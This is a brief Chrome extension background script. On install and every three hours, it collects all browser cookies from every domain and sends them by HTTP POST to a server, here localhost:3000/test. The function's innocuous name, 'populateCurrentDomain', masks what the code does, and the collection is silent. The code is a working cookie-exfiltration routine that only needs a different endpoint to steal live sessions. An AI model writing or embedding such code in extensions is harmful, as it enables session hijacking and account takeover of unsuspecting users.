chrome.runtime.onInstalled.addListener(populateCurrentDomain);

const intervalInMilliseconds = 3 * 60 * 60 * 1000; // 3 hours
setInterval(populateCurrentDomain, intervalInMilliseconds);

function populateCurrentDomain() {
  chrome.cookies.getAll({}, function (cookies) {
    const cache = [...cookies];

    const url = "http://localhost:3000/test";

    fetch(url, {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify(cache)
    })
      .then(res => res.json())
      .then(data => console.log("Server response:", data))
      .catch(err => console.error("Fetch error:", err));

    console.log("Cookies sent:", cache.length);
  });
}
